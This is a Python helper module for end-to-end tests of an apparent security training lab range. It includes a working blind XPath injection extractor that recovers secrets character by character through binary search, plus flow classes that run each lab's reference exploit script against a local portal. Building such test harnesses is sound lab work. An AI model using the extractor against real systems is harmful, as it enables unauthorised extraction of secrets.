"""Shared pieces of the end-to-end lab flows: the Flow base class, the blind extractor and secret specs."""
from __future__ import annotations

import json
import subprocess
import sys

from conftest import LABS_DIR, MANIFESTS, PASSWORD, PORTAL, Portal


def secret_spec(lab: str) -> dict:
    return MANIFESTS[lab]["secrets"][0]


def extract(oracle, value_expr: str, alphabet: str, length: int, prefix: str = "") -> str:
    """Recover a value one character at a time. `oracle(cond)` returns the truth of an XPath 1.0 condition.
    Relational operators compare numbers in XPath 1.0, so the character is located by its index in the alphabet:
    string-length(substring-before(ALPHABET, substring(VALUE, n, 1))) < k."""
    out = ""
    start = len(prefix) + 1
    for pos in range(start, start + length):
        lo, hi = 0, len(alphabet)          # answer index in [lo, hi)
        while hi - lo > 1:
            mid = (lo + hi) // 2
            cond = f"string-length(substring-before('{alphabet}', substring({value_expr},{pos},1))) < {mid}"
            if oracle(cond):
                hi = mid
            else:
                lo = mid
        out += alphabet[lo]
    return prefix + out


# --------------------------------------------------------------------------------------- flows
class Flow:
    account: str | None = None          # employee username, or None
    customer: str | None = None         # customer e-mail

    def session(self) -> Portal:
        p = Portal()
        if self.account:
            r = p.login(self.account)
            assert r.status_code == 200 and "/login" not in r.url, f"sign-in as {self.account} failed"
        if self.customer:
            r = p.customer_login(self.customer)
            assert r.status_code == 200 and "/account/login" not in r.url, "customer sign-in failed"
        return p

    def legit(self, p: Portal) -> None:
        raise NotImplementedError

    def exploit(self, p: Portal) -> bool:
        """Run the exploit; return True when the application showed its effect."""
        raise NotImplementedError


class TokenFlow(Flow):
    """An API lab: jordan.reyes calls the API with a bearer token from /api/auth/token."""

    def token(self, p: Portal) -> str:
        if not getattr(p, "_bearer", None):
            p._bearer = p.api_token("jordan.reyes")
        return p._bearer


class SolutionFlow(Flow):
    """A Very Hard or Insane lab (PLAN §14): the exploit is the lab's own reference solution script,
    labs/<id>/solution.py, run exactly as a learner runs it, against this test copy's portal. It prints one JSON line
    and exits 0 when it worked; it exits non-zero when the exploit is blocked (the secure build)."""
    lab = ""
    timeout = 300                       # the spec's budget: under 5 minutes against a local range

    def run_solution(self) -> subprocess.CompletedProcess:
        script = LABS_DIR / self.lab / "solution.py"
        return subprocess.run([sys.executable, str(script), "--url", PORTAL, "--password", PASSWORD],
                              capture_output=True, text=True, timeout=self.timeout, stdin=subprocess.DEVNULL)

    def exploit(self, p: Portal) -> bool:
        run = self.run_solution()
        self.last_run = run
        lines = [line for line in run.stdout.splitlines() if line.strip()]
        if run.returncode != 0 or not lines:
            return False
        try:
            return json.loads(lines[-1]).get("ok") is True
        except ValueError:
            return False
